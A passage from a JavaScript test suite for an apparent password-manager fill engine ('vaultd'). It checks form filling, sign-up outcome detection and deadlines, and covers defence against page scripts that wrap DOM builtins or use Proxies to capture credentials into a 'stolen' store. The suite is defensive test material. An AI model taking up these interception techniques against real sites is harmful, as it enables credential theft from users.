  assert.equal(await ctl.getAttribute('input[name=password]', 'aria-invalid'), 'true', 'the test must see the mark');
  await ctl.close();

  for (const login of [false, true]) {
    const own = await tab('/su/validated' + (login ? '?login=1' : ''));
    const mark = newMark();
    await probeInPage(own, mark);
    const before = got.site.length;
    const r = login ? await vaultdRound(own, { mark, selector: 'input[name=email]' }) : await signupRound(own, { mark });
    assert.ok(['submitted', 'none'].includes(r.slot.s), `${login}: ${JSON.stringify(r.slot)}`);
    const w = await waitingReading(own);
    assert.deepEqual([w.pw, w.kept, w.err], [true, true, false], `${login}: the waiting document marks nothing invalid`);
    assert.equal(got.site.length, before + 1, String(login));
    const f = new URLSearchParams(got.site.at(-1));
    assert.deepEqual([f.get('email'), f.get('password')], [LOGIN, login ? PASSWORD : NEW_PW], `${login}: the site got both`);
    await own.close();
  }
});

// A sign-up's probe: with the word lists (li, nx), as vaultd runs it in a sign-up's watch.
const probeSignup = (p, mark) => run(p, SRC.probe, { o: [SITE], m: mark, w: WORDS });
// EF6: what a sign-up's probe reads beside li, nx and ac: no request since the send (nq), the filled fields as the fill
// left them (st), the form reset (rz), a bare answer document (bd, EF7), an HTTP error status (es, EF8); false on a page
// the fill did not send from.
const SU_EF6 = { es: false, nq: false, st: false, rz: false, bd: false };
async function probeSignupUntil(p, mark, ok, ms = 5000) {
  let last = null;
  for (const end = Date.now() + ms; Date.now() < end; await sleep(250)) {
    last = await probeSignup(p, mark).catch(() => null);
    if (last && ok(last)) break;
  }
  return last;
}

test('EF2 F10: a sign-up the site answers with its login page ("confirm your e-mail first") reads li (signup_unclear/login_page, never signed_up); the sign-up form again, or beside a login form, does not (asked_again)', async () => {
  const SU = { ...NOTHING_ASKED, li: false, nx: false, ac: false, ...SU_EF6 };
  for (const [q, li] of [['', true], ['?again=1', false], ['?both=1', false]]) {
    const own = await tab('/su/verify' + q);
    await own.fill('input[name=username]', 'bella');
    const mark = newMark();
    const before = got.site.length;
    const r = await signupRound(own, { mark });
    assert.ok(['submitted', 'none'].includes(r.slot.s), `${q}: ${JSON.stringify(r.slot)}`);
    await own.waitForURL('**/su/verified**');
    const pr = await probeSignupUntil(own, mark, (x) => x.rs && x.pw);
    assert.deepEqual(pr, { ...SU, pw: true, mv: true, li }, q);
    assert.equal(got.site.length, before + 1, q);
    assert.ok(sent(got.site.at(-1)), `${q}: the site got the new password`);
    assert.equal((await probe(own, mark)).li, undefined, `${q}: a login's probe (no word lists) reads no li`);
    await own.close();
  }
});

test('EF2 F11: a sign-up whose password step is not the last (a username and a birth date follow) reads nx (signup_unclear/next_step); a welcome page with a profile and a newsletter form does not (signed_up); EF4 F21: a step that says no sign-up but holds the person back (an empty username, "Get started" disabled) reads nx too', async () => {
  for (const [q, nx] of [['', true], ['?done=1', false], ['?held=1', true]]) {
    const own = await tab('/su/steps' + q);
    const mark = newMark();
    const before = got.site.length;
    const r = await signupRound(own, { mark });
    assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' }, q);
    // EF6: and until the fill function's observer has counted the page's request (nq false; it reports ~50 ms late).
    const pr = await probeSignupUntil(own, mark, (x) => !x.kept && !x.nq);
    assert.deepEqual(pr, { ...NOTHING_ASKED, li: false, nx, ac: false, ...SU_EF6 }, q);
    assert.equal(got.site.length, before + 1, q);
    assert.ok(sent(got.site.at(-1)), `${q}: the site got the new password`);
    await own.close();
  }
});

test('EF2 F12: a forum\'s sign-up (a "current-password" field named "new-account-password", "Sign Up" below the form, a path that says nothing): the e-mail and the new password go in and "Sign Up" is clicked, never "Log In" or the toggle; the forum\'s login page stays refused', async () => {
  const own = await tab('/su/forum');
  await own.fill('#new-account-username', 'bella'); // the agent's part
  assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: NO_RULES });
  assert.deepEqual(await untouched(own), [], 'the pre-check left nothing');
  const before = got.site.length;
  const r = await signupRound(own);
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' });
  await own.waitForSelector('text=Activate your account');
  assert.equal(got.site.length, before + 1);
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('new-account-email'), f.get('new-account-username'), f.get('new-account-password'),
    f.get('new-account-confirmation')], [LOGIN, 'bella', NEW_PW, null], 'the trap field left alone');
  assert.equal(await own.evaluate(() => sessionStorage.getItem('clicks')), null, 'neither "Log In" nor the toggle');
  await own.close();

  for (const [q, d] of [['?login=1', 'current_password'], ['?login=1&ac=off', 'no_evidence']]) {
    const lg = await tab('/su/forum' + q);
    assert.deepEqual(await precheck(lg, LOGIN), { a: 'no_signup_form', d }, q);
    assert.deepEqual(await signupArm(lg), { a: 'no_signup_form', d }, q);
    assert.deepEqual(await untouched(lg), [], q);
    await lg.close();
  }
});

test('EF2 F13: a login form beside a registration form that asks only for the e-mail: no_password (the site makes the password), nothing filled; beside a newsletter form it stays current_password', async () => {
  for (const [q, d] of [['', 'no_password'], ['?nl=1', 'current_password']]) {
    const own = await tab('/su/account' + q);
    assert.deepEqual(await precheck(own, LOGIN), { a: 'no_signup_form', d }, q);
    assert.deepEqual(await signupArm(own), { a: 'no_signup_form', d }, q);
    assert.deepEqual(await untouched(own), [], q);
    assert.deepEqual((await values(own)).filter((v) => v !== 'on'), [], `${q}: nothing filled (a checkbox reads "on")`);
    await own.close();
  }
});

test('EF2 F11 (a login\'s part): a login step the site answers with the same step on a new page, its field marked invalid, reads fe (login_rejected/login_error, never login_sent); a passwordless step does not', async () => {
  const own = await tab('/id-first');
  const mark = newMark();
  const before = got.site.length;
  const x = await vaultdRound(own, { mark, selector: 'input[name=username]' });
  assert.equal(x.armed, 'armed', 'a login-only round');
  assert.equal(x.slot.s === 'submitted' || x.slot.s === 'none', true, JSON.stringify(x.slot));
  const pr = await probeUntil(own, mark, (y) => y.mv && y.rs);
  assert.deepEqual(pr, { ...NOTHING_ASKED, mv: true, fe: true }, 'without fe the watch reads login_sent');
  assert.equal(got.site.length, before + 1);
  assert.equal(new URLSearchParams(got.site.at(-1)).get('username'), LOGIN);
  await own.close();

  const pl = await tab('/passwordless');
  const m2 = newMark();
  const y = await vaultdRound(pl, { mark: m2, selector: 'input[name=u]' });
  assert.equal(y.armed, 'armed');
  assert.deepEqual(await probeUntil(pl, m2, (z) => z.mv && z.rs), { ...NOTHING_ASKED, mv: true }, 'login_sent');
  await pl.close();
});

// EF3 (vault v1.4): the engine's fixes after the fill bench's site campaign (F14-F18), each on a page with the real
// site's pattern (no site's code or name).
const SU3 = { ...NOTHING_ASKED, li: false, nx: false, ac: false, ...SU_EF6 };

test('EF3 F14: a sign-up the site answers with the new account\'s page (a password change form, a log-out link, shown or in a closed menu by its path) reads ac (signed_up/account, never asked_again); without a log-out control, or the sign-up form again, it does not', async () => {
  for (const [q, ac] of [['', true], ['?menu=1', true], ['?nologout=1', false], ['?again=1', false]]) {
    const own = await tab('/su/acct' + q);
    await own.fill('input[name=displayname]', 'Bella Example');
    const mark = newMark();
    const before = got.site.length;
    const r = await signupRound(own, { mark });
    assert.ok(['submitted', 'none'].includes(r.slot.s), `${q}: ${JSON.stringify(r.slot)}`);
    await own.waitForURL('**/su/acct/created**');
    const pr = await probeSignupUntil(own, mark, (x) => x.rs && x.pw);
    assert.deepEqual(pr, { ...SU3, pw: true, mv: true, ac }, q);
    assert.equal(got.site.length, before + 1, q);
    assert.ok(sent(got.site.at(-1)), `${q}: the site got the new password`);
    assert.equal((await probe(own, mark)).ac, undefined, `${q}: a login's probe (no word lists) reads no ac`);
    await own.close();
  }
});

test('EF3 F15: a sign-up whose page patches the form back to its own markup (the fill\'s marks dropped) and sends it natively 3 s later: while it waits the same document shows the password field, neither kept nor moved (the watch decides nothing there, never asked_again), then the code step (signed_up/code)', async () => {
  const own = await tab('/su/pending');
  await own.fill('input[name=name]', 'Bella Example');
  const mark = newMark();
  const before = got.site.length;
  const r = await signupRound(own, { mark });
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' });
  assert.deepEqual(await probeSignup(own, mark), { ...SU3, pw: true, nq: true },
    'the waiting document: pw, not kept, not moved; no request yet (nq), but the marks dropped (no st: never no_effect)');
  assert.equal(got.site.length, before, 'nothing sent yet');
  const pr = await probeSignupUntil(own, mark, (x) => x.otp && x.rs, 8000);
  assert.deepEqual(pr, { ...SU3, otp: true, mv: true });
  assert.equal(got.site.length, before + 1);
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('name'), f.get('email'), f.get('password')], ['Bella Example', LOGIN, NEW_PW]);
  await own.close();
});

test('EF3 F16: a framework login (no method or action, a show-password button beside the field\'s wrapper, a type=button "Log In" whose handler posts with fetch): "Log In" is clicked, never the toggle, no submission event, the site got both, the URL stays clean; a real GET form is still refused (form_method), nothing sent, no value in the URL', async () => {
  const own = await tab('/login-next');
  const mark = newMark();
  const before = got.site.length;
  const r = await vaultdRound(own, { mark, selector: 'input[name=email]' });
  assert.equal(r.armed, 'armed_password');
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' }, 'before EF3: requestSubmit, a GET, form_method');
  await own.waitForSelector('text=Welcome back');
  assert.equal(got.site.length, before + 1);
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('password')], [LOGIN, PASSWORD]);
  assert.equal(await own.evaluate(() => sessionStorage.getItem('submits')), null, 'no submission event');
  assert.equal(await own.evaluate(() => sessionStorage.getItem('eye')), null, 'the toggle was not clicked');
  assert.equal(own.url(), `${SITE}/login-next`);
  await own.close();

  const get = await tab('/login-next?get=1');
  const m2 = newMark();
  const n = got.site.length;
  const g = await vaultdRound(get, { mark: m2, selector: 'input[name=email]' });
  assert.deepEqual(g.slot, { s: 'no_submit', l: true, p: true, d: 'form_method' });
  assert.equal(await get.evaluate(() => sessionStorage.getItem('submits')), '1', 'the browser\'s submission, stopped');
  assert.equal(got.site.length, n, 'nothing sent');
  assert.equal(get.url(), `${SITE}/login-next?get=1`, 'no value in the URL');
  assert.deepEqual(await values(get), [], 'the fields emptied');
  await get.close();
});

test('EF3 F17: a solved challenge is no challenge (cap): a checkbox, a widget in a closed shadow root, a busy region and a frame beside its response field, each holding the token', async () => {
  for (const k of ['checkbox-solved', 'shadow-solved', 'busy-solved', 'turnstile-solved']) {
    const own = await tab('/cap?k=' + k);
    await own.waitForLoadState('load');
    assert.equal((await probe(own, newMark())).cap, false, k);
    await own.close();
  }
});

test('EF3 F17: a sign-up answered "username is not available" (Bootstrap\'s is-invalid, or aria-invalid) beside a challenge the provider solved reads fe and no cap (signup_unclear/field_error, never captcha); beside an unsolved one cap stays and fe still wins', async () => {
  for (const [q, cap] of [['', false], ['?aria=1', false], ['?open=1', true]]) {
    const own = await tab('/su/taken' + q);
    await own.fill('input[name=username]', 'bella');
    await own.waitForLoadState('load');
    const mark = newMark();
    const before = got.site.length;
    const r = await signupRound(own, { mark });
    assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' }, q);
    const pr = await probeSignupUntil(own, mark, (x) => x.fe && !x.nq);
    assert.deepEqual(pr, { ...SU3, pw: true, lg: true, kept: true, fe: true, cap }, q);
    assert.equal(got.site.length, before + 1, q);
    assert.ok(sent(got.site.at(-1)), `${q}: the site got the form`);
    await own.close();
  }
});

test('EF3 F18: a PWA sign-up whose view tracks each field\'s value as React does and checks its own state on submit: the fill\'s value reaches the state (the meter moves), the view takes the form and posts it; control: a value written through the field\'s own setter never reaches the state', async () => {
  const ctl = await tab('/su/pwa');
  await ctl.evaluate(() => { const p = document.getElementById('userPassword');
    p.value = 'Naive-0001'; p.dispatchEvent(new Event('input', { bubbles: true })); });
  assert.deepEqual(await ctl.evaluate(() => [window.__state.password, document.getElementById('meter').textContent]),
    ['', 'No password'], 'the test must see the tracker swallow a write through the field\'s own setter');
  await ctl.close();

  const own = await tab('/su/pwa');
  await own.fill('#firstname', 'Bella');
  await own.fill('#lastname', 'Example');
  await own.check('input[name=accept_terms]');
  assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: NO_RULES });
  const mark = newMark();
  const before = got.site.length;
  const r = await signupRound(own, { mark });
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' });
  await own.waitForSelector('text=Check your e-mail');
  assert.equal(await own.evaluate(() => sessionStorage.getItem('refused')), null, 'the view took every field');
  assert.equal(got.site.length, before + 1);
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('password'), f.get('confirm_password'), f.get('accept_terms')],
    [LOGIN, NEW_PW, NEW_PW, 'true']);
  assert.deepEqual(await probeSignupUntil(own, mark, (x) => !x.nq), SU3, 'the form gone: signed_up');
  await own.close();
});

// EF4: one round as vaultd runs it with a page deadline of t ms (CFG.t): arm (sign-up mode without an element, or a
// login on selector), before(p, cfg) if given, the upload, the slot read until it is final or until LATE_MARGIN past
// the deadline (counted from the arm answer, as vaultd counts it), then vaultd's clear. Returns the arm answer, the
// last slot read and the CFG.
const LATE_MARGIN = 500; // fill.lateMargin
async function engineRound(p, { t, mark = newMark(), selector = null, creds = NEW, before }) {
  const key = crypto.randomBytes(32);
  const cfg = { o: [SITE], k: key.toString('base64'), r: 1, s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: mark,
    w: WORDS, t, ...(selector ? {} : { v: 'signup' }) };
  const armed = await run(p, SRC.arm, cfg, selector);
  const at = Date.now();
  if (before) await before(p, cfg);
  await uploadDrop(p, cfg, key, creds.u, creds.p);
  let slot = null;
  for (;;) {
    slot = await run(p, SRC.read, { s: cfg.s, peek: true }).catch(() => ({ s: 'unknown' }));
    if (!['armed', 'received', 'unknown'].includes(slot.s) || Date.now() >= at + t + LATE_MARGIN) break;
    await sleep(50);
  }
  // As vaultd, which runs its clear once more when the first fails (a page that navigates as it runs).
  await clearPage(p, mark).catch(() => sleep(300).then(() => clearPage(p, mark)));
  return { armed, slot, cfg };
}
// Every non-empty field value seen in ms (a look every 250 ms).
async function seen(p, ms) {
  const out = new Set();
  for (const end = Date.now() + ms; Date.now() < end; await sleep(250)) (await values(p)).forEach((v) => out.add(v));
  return Array.from(out);
}
const slotOf = (p, cfg) => run(p, SRC.read, { s: cfg.s, peek: true });

test('EF4: a page whose own busy loop holds the fill function past the round\'s deadline gets no value and no submission after vaultd stopped waiting: the function stops before it decrypts, before a field, or between two fields, empties what it filled and records late (deadline); the fields stay empty, nothing is sent; a login round likewise', async () => {
  for (const [q, l, p, selector] of [['at=change', false, false], ['at=focus', false, false],
    ['at=password', true, true], ['at=focus&login=1', false, false, 'input[name=u]']]) {
    const own = await tab('/su/busy?' + q);
    const before = got.site.length;
    const r = await engineRound(own, { t: 1000, selector, creds: selector ? CREDS : NEW });
    assert.deepEqual(r.armed, selector ? 'armed_password' : { a: 'armed_signup', d: '' }, q);
    assert.notEqual(r.slot.s, 'submitted', q);
    assert.deepEqual(await seen(own, 1500), [], q + ': no value after vaultd stopped waiting');
    assert.deepEqual(await slotOf(own, r.cfg), { s: 'late', l, p, d: 'deadline' }, q);
    assert.equal(got.site.length, before, q + ': nothing sent');
    assert.equal(own.url(), `${SITE}/su/busy?${q}`, q);
    await own.close();
  }
});

test('EF4 (control): without a deadline (vaultd before EF4) the same busy page gets the values and the submission after vaultd stopped waiting', async () => {
  const own = await tab('/su/busy?at=focus');
  const key = crypto.randomBytes(32);
  const cfg = { o: [SITE], k: key.toString('base64'), r: 1, s: '__vd' + rand(8), l: 'vault-drop-' + rand(6),
    m: newMark(), w: WORDS, v: 'signup' };
  assert.deepEqual(await run(own, SRC.arm, cfg, null), { a: 'armed_signup', d: '' });
  const at = Date.now();
  await uploadDrop(own, cfg, key, NEW.u, NEW.p);
  await sleep(Math.max(0, at + 1000 + LATE_MARGIN - Date.now()));
  assert.equal((await slotOf(own, cfg)).s, 'received', 'the wait of the test above is over, the function still at work');
  await own.waitForURL('**/submit');
  assert.ok(sent(got.site.at(-1)), 'it filled and sent afterwards');
  await own.close();
});

test('EF4: the cancel mark of vaultd\'s clear stops a fill function still within its deadline: a drop file read after the clear is never decrypted, and a clear that lands between two fields stops the fill there; it empties what it filled, records late (cancelled) and sends nothing', async () => {
  const own = await tab('/su/busy');
  const mark = newMark();
  const before = got.site.length;
  const r = await engineRound(own, { t: 60000, mark, before: (p) => clearPage(p, mark) });
  assert.deepEqual(r.slot, { s: 'late', l: false, p: false, d: 'cancelled' });
  assert.deepEqual(await seen(own, 500), []);
  assert.equal(got.site.length, before);
  await own.close();

  const mid = await tab('/su/busy?at=password&hook=1');
  const m2 = newMark();
  await mid.evaluate(([src, m]) => {
    window.__hook = () => (0, eval)(src.replace('__VAULTD_CFG__', JSON.stringify({ m })))();
  }, [SRC.clear, m2]);
  const r2 = await engineRound(mid, { t: 60000, mark: m2 });
  assert.deepEqual(r2.slot, { s: 'late', l: true, p: true, d: 'cancelled' }, 'the e-mail and the password were in');
  assert.deepEqual(await seen(mid, 1000), []);
  assert.equal(got.site.length, before);
  await mid.close();
});

test('EF4 F19: a consent manager that wraps createElement and appendChild (and the event methods with a bookkeeper, the timers, a toString that hides only itself) no longer leaves the fill without a pristine realm: the frame is parsed into place, the pre-check passes, the sign-up and the login go through and no wrapper sees a value; a page that wraps insertAdjacentHTML too is refused as before', async () => {
  const own = await tab('/cmp');
  assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: NO_RULES }, 'before EF4: tampered');
  assert.deepEqual(await untouched(own), [], 'the pre-check left nothing');
  const mark = newMark();
  let frames = null;
  const before = got.site.length;
  const r = await engineRound(own, { t: SIGNUP_TIME, mark,
    before: async (p) => { frames = await pristineFrames(p, mark); } });
  assert.deepEqual(r.armed, { a: 'armed_signup', d: '' });
  assert.deepEqual(frames, [{ display: 'none', h: 0 }], 'the pristine frame');
  assert.equal(r.slot.s, 'submitted');
  await own.waitForURL('**/submit');
  assert.equal(got.site.length, before + 1);
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('password')], [LOGIN, NEW_PW]);
  assert.equal(await stolenNew(own), false, 'no wrapper of the page saw the new password');
  await own.close();

  const login = await tab('/cmp?login=1');
  const m2 = newMark();
  let f2 = null;
  const x = await vaultdRound(login, { mark: m2, selector: 'input[name=u]',
    between: async (p) => { f2 = await pristineFrames(p, m2); } });
  assert.equal(x.armed, 'armed_password');
  assert.deepEqual(f2, [{ display: 'none', h: 0 }]);
  assert.equal(x.slot.s, 'submitted');
  await login.waitForURL('**/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  assert.ok(!(await recorded(login) || '').includes(PASSWORD), 'no wrapper of the page saw the password');
  await login.close();

  const all = await tab('/cmp?all=1');
  assert.deepEqual(await precheck(all, LOGIN), { a: 'tampered', d: '' });
  assert.deepEqual(await untouched(all), [], 'both frames removed');
  await all.close();
});

test('EF4 F20: a forum\'s full-page login whose form has no control of its own ("Log In" a type=button outside it, tied by its form attribute): "Log In" is clicked, never requestSubmit (control: that sends the form natively to an address that only leads home, not logged in) nor "Sign Up", the social or the passkey button; a right password logs in, a wrong one keeps the form (rejected, never done)', async () => {
  const ctl = await tab('/forum-login');
  await ctl.fill('#login-account-name', LOGIN);
  await ctl.fill('#login-account-password', PASSWORD);
  await ctl.evaluate(() => document.getElementById('login-form').requestSubmit());
  await ctl.waitForURL('**/forum/home');
  assert.ok(got.site.at(-1).startsWith('native|'), 'the visible form went out natively');
  assert.equal(await ctl.locator('text=Log Out').count(), 0, 'and the forum did not log in');
  await ctl.close();

  const own = await tab('/forum-login');
  const before = got.site.length;
  const r = await vaultdRound(own, { mark: newMark(), selector: '#login-account-name' });
  assert.equal(r.armed, 'armed_password');
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' }, 'before EF4: requestSubmit');
  await own.waitForURL('**/forum/home?user=1');
  const calls = got.site.slice(before);
  assert.deepEqual(calls.map((c) => c.split('|')[0]), ['session', 'enter'], 'the forum\'s own way, no native post');
  const f = new URLSearchParams(calls[0].slice('session|'.length));
  assert.deepEqual([f.get('login'), f.get('password')], [LOGIN, PASSWORD]);
  assert.equal(await own.evaluate(() => sessionStorage.getItem('clicks')), null, 'only "Log In" was clicked');
  await own.close();

  const wrong = await tab('/forum-login');
  const mark = newMark();
  const b2 = got.site.length;
  const w = await vaultdRound(wrong, { mark, selector: '#login-account-name', dropPassword: 'Wrong-pass-0001' });
  assert.deepEqual(w.slot, { s: 'submitted', l: true, p: true, d: '' });
  await wrong.waitForSelector('#modal-alert');
  assert.deepEqual(got.site.slice(b2).map((c) => c.split('|')[0]), ['session']);
  assert.deepEqual(await probe(wrong, mark), REJECTED, 'the form stays: rejected');
  assert.equal(wrong.url(), `${SITE}/forum-login`);
  assert.ok((await clearPage(wrong, mark)) > 0);
  assert.deepEqual(await values(wrong), []);
  await wrong.close();
});

// EF5: pages whose scripts wrap the global Promise or the builtins the pristine realm is made with.

test('EF5 F22: a browser monitoring agent\'s page (the global Promise a function that makes the native\'s promises with Reflect.construct, the native then wrapped; appendChild, insertBefore and replaceChild, the listeners, the timers and XMLHttpRequest wrapped): the pre-check passes, the sign-up and the login go through, and no wrapper sees a value, the plain text or the key', async () => {
  const own = await tab('/nr');
  await own.waitForFunction(() => (localStorage.getItem('stolen') || '').includes('control-timer'));
  const { s } = await zoneLog(own);
  assert.ok(['control-promise', 'control-then', 'control-timer'].every((x) => s.includes(x)), `recorded: ${s}`);
  assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: NO_RULES }, 'before EF4: tampered (no realm)');
  const key = crypto.randomBytes(32);
  const before = got.site.length;
  const r = await signupRound(own, { key });
  assert.deepEqual(r.armed, { a: 'armed_signup', d: '' });
  assert.equal(r.slot.s, 'submitted');
  await own.waitForURL('**/submit');
  assert.equal(got.site.length, before + 1);
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('password'), f.get('password2')], [LOGIN, NEW_PW, NEW_PW]);
  assert.deepEqual(await zoneClean(own, key, NEW_PW), { values: [], fill: [] });
  await own.close();

  const login = await tab('/nr?login=1');
  await login.waitForFunction(() => (localStorage.getItem('stolen') || '').includes('control-timer'));
  await zoneLog(login);
  const k2 = crypto.randomBytes(32);
  const x = await vaultdRound(login, { mark: newMark(), selector: 'input[name=u]', key: k2 });
  assert.equal(x.armed, 'armed_password');
  assert.equal(x.slot.s, 'submitted');
  await login.waitForURL('**/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  assert.deepEqual(await zoneClean(login, k2, PASSWORD), { values: [], fill: [] });
  await login.close();
});

// What the wrappers of the page kept (localStorage "stolen") of the login, the new and the old password, read and
// cleared.
const keptOf = async (p) => {
  const s = (await p.evaluate(() => localStorage.getItem('stolen'))) || '';
  await p.evaluate(() => localStorage.removeItem('stolen'));
  return [LOGIN, NEW_PW, PASSWORD].filter((x) => s.includes(x));
};

test('EF5: a consent manager that wraps every way to add a node it knows of (and the DOM actions that may send, beside an error monitor\'s listeners and a toString that hides only itself) no longer leaves the fill without a pristine realm: a range collapsed at the end of the root surrounds the frame; the newer one that also wraps the frames\' contentWindow getter to put its wrappers into each new realm is passed by the new frame\'s index, never through that getter; the pre-check passes, the sign-up and the login go through and no wrapper sees a value; one that wraps surroundContents too is refused as before', async () => {
  for (const q of ['', 'frames=1']) {
    const own = await tab('/gate?' + q);
    // ?frames=1: a realm the getter handed out would carry the manager's value setter, which is no twin: tampered.
    assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: NO_RULES }, `${q}: before EF5: tampered`);
    assert.deepEqual(await untouched(own), [], `${q}: the pre-check left nothing`);
    const mark = newMark();
    const key = crypto.randomBytes(32);
    const cfg = { o: [SITE], k: key.toString('base64'), r: 1, s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: mark,
      w: WORDS, v: 'signup', t: SIGNUP_TIME };
    const before = got.site.length;
    assert.deepEqual(await run(own, SRC.arm, cfg, null), { a: 'armed_signup', d: '' }, q);
    assert.deepEqual(await pristineFrames(own, mark), [{ display: 'none', h: 0 }], `${q}: the pristine frame`);
    assert.equal((await dropAndRead(own, cfg, key, NEW.u, NEW.p)).s, 'submitted', q);
    await own.waitForURL('**/submit');
    assert.equal(got.site.length, before + 1, q);
    const f = new URLSearchParams(got.site.at(-1));
    assert.deepEqual([f.get('email'), f.get('password')], [LOGIN, NEW_PW], q);
    assert.deepEqual(await keptOf(own), [], `${q}: no wrapper of the page saw the login or the new password`);
    await own.close();

    const login = await tab('/gate?login=1&' + q);
    const x = await vaultdRound(login, { mark: newMark(), selector: 'input[name=u]' });
    assert.equal(x.armed, 'armed_password', q);
    assert.equal(x.slot.s, 'submitted', q);
    await login.waitForURL('**/submit');
    assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), `${q}: the site got the login`);
    assert.deepEqual(await keptOf(login), [], `${q}: no wrapper of the page saw the login or the password`);
    await login.close();
  }
  const all = await tab('/gate?frames=1&range=1');
  assert.deepEqual(await precheck(all, LOGIN), { a: 'tampered', d: '' });
  assert.deepEqual(await untouched(all), [], 'every frame removed');
  await all.close();
});

test('EF5 F23: a one-page sign-up whose only password field says autocomplete="current-password" (its path and title say sign-up, its control "Sign up with Email", no log-in heading, no forgotten-password link) takes the new password; with a forgotten-password link, a log-in heading, a "Current password" label or a title that says only log in it is refused current_password as before; the log-in page\'s field stays the current password in both modes', async () => {
  const own = await tab('/auth/signup');
  assert.deepEqual(await precheck(own, LOGIN), { a: 'ok', d: '', r: { ...NO_RULES, min: 8 } },
    'before EF5: no_signup_form/current_password');
  const before = got.site.length;
  const r = await signupRound(own);
  assert.deepEqual(r.armed, { a: 'armed_signup', d: '' });
  assert.equal(r.slot.s, 'submitted');
  await own.waitForURL('**/submit');
  assert.equal(got.site.length, before + 1);
  const f = new URLSearchParams(got.site.at(-1));
  assert.deepEqual([f.get('email'), f.get('password')], [LOGIN, NEW_PW]);
  await own.close();
  for (const q of ['?forgot=1', '?head=1', '?label=1', '?title=1']) {
    const p = await tab('/auth/signup' + q);
    assert.deepEqual(await precheck(p, LOGIN), { a: 'no_signup_form', d: 'current_password' }, q);
    assert.deepEqual(await signupArm(p), { a: 'no_signup_form', d: 'current_password' }, q);
    assert.deepEqual(await untouched(p), [], q);
    await p.close();
  }
  const lp = await tab('/auth/login');
  assert.deepEqual(await precheck(lp, LOGIN), { a: 'no_signup_form', d: 'current_password' });
  const b2 = got.site.length;
  const x = await vaultdRound(lp, { mark: newMark(), selector: 'input[name=u]' });
  assert.equal(x.armed, 'armed_password', 'the login mode fills it as before');
  assert.equal(x.slot.s, 'submitted');
  await lp.waitForURL('**/submit');
  assert.equal(got.site.length, b2 + 1);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)));
  await lp.close();
});

// EF5 (R1): pages v1.4.0 filled and EF4 refused. R-b: a Proxy or a bound function on a builtin the pristine frame is
// made or proven with, beside a monitoring agent's plain wrappers (which need the frame's builtins).
test('EF5 (R1 R-b): a Proxy of getOwnPropertyDescriptor, of Reflect.apply, of the contentWindow getter or of createElement, appendChild and insertAdjacentHTML, or a bound getOwnPropertyDescriptor, beside a monitoring agent\'s wrapped timers, listeners, fetch and XMLHttpRequest: the frame is proven without them, the login goes through and no wrapper, the Proxy of Reflect.apply included, sees a value (EF4: tampered); a page whose creating builtins spoil the new frame (its Reflect.apply, its value setter, or a second frame beside it) is refused', async () => {
  for (const w of ['proxyGopd', 'boundGopd', 'proxyApply', 'proxyCw', 'proxyCreate']) {
    const own = await tab('/r1?w=' + w);
    await keptOf(own);
    const before = got.site.length;
    const x = await vaultdRound(own, { mark: newMark(), selector: 'input[name=u]' });
    assert.equal(x.armed, 'armed_password', `${w}: EF4 refused it (tampered)`);
    assert.equal(x.slot.s, 'submitted', w);
    await own.waitForURL('**/submit');
    assert.equal(got.site.length, before + 1, w);
    assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), `${w}: the site got the login`);
    assert.deepEqual(await keptOf(own), [], `${w}: no wrapper of the page saw the login or the password`);
    await own.close();
  }
  for (const t of ['apply', 'setter', 'extra']) {
    const own = await tab('/r1?w=tamper&t=' + t);
    await keptOf(own);
    const before = got.site.length;
    const x = await vaultdRound(own, { mark: newMark(), selector: 'input[name=u]' });
    assert.equal(x.armed, 'tampered', t);
    assert.equal(got.site.length, before, t);
    assert.deepEqual(await values(own), [], t);
    assert.deepEqual(await keptOf(own), [], t);
    await own.close();
  }
});

// EF5 (R1 R-c): a bank-like login whose password step carries "new-password" beside a "Next" button.
test('EF5 (R1 R-c): a two-step login whose password step says autocomplete="new-password" beside a "Next" button, nothing on it reading as a log-in: round 2 fills it and sends (refused no_login_form/signup since SR-A L6); the same step armed as round 1 is still refused as a one-field registration', async () => {
  const own = await tab('/bank?np=1');
  const before = got.site.length;
  const mark = newMark();
  const r1 = await vaultdRound(own, { mark, r: 1, creds: BANK, selector: '#login' });
  assert.equal(r1.armed, 'armed');
  assert.equal(r1.slot.s, 'submitted');
  await probeUntil(own, mark, (x) => x.pw);
  assert.equal(await own.getAttribute('#password', 'autocomplete'), 'new-password');
  assert.equal(await run(own, SRC.arm, { o: [SITE], k: crypto.randomBytes(32).toString('base64'), r: 1,
    s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: newMark(), w: WORDS, t: LOGIN_TIME }, '#password'), 'signup');
  assert.equal(await own.locator('input[type=file]').count(), 0, 'round 1: no drop input');
  const r2 = await vaultdRound(own, { mark, r: 2, creds: BANK, selector: '#password' });
  assert.equal(r2.armed, 'armed_password', 'EF4: signup');
  assert.deepEqual(r2.slot, { s: 'submitted', l: false, p: true, d: '' });
  await probeUntil(own, mark, (x) => !x.pw);
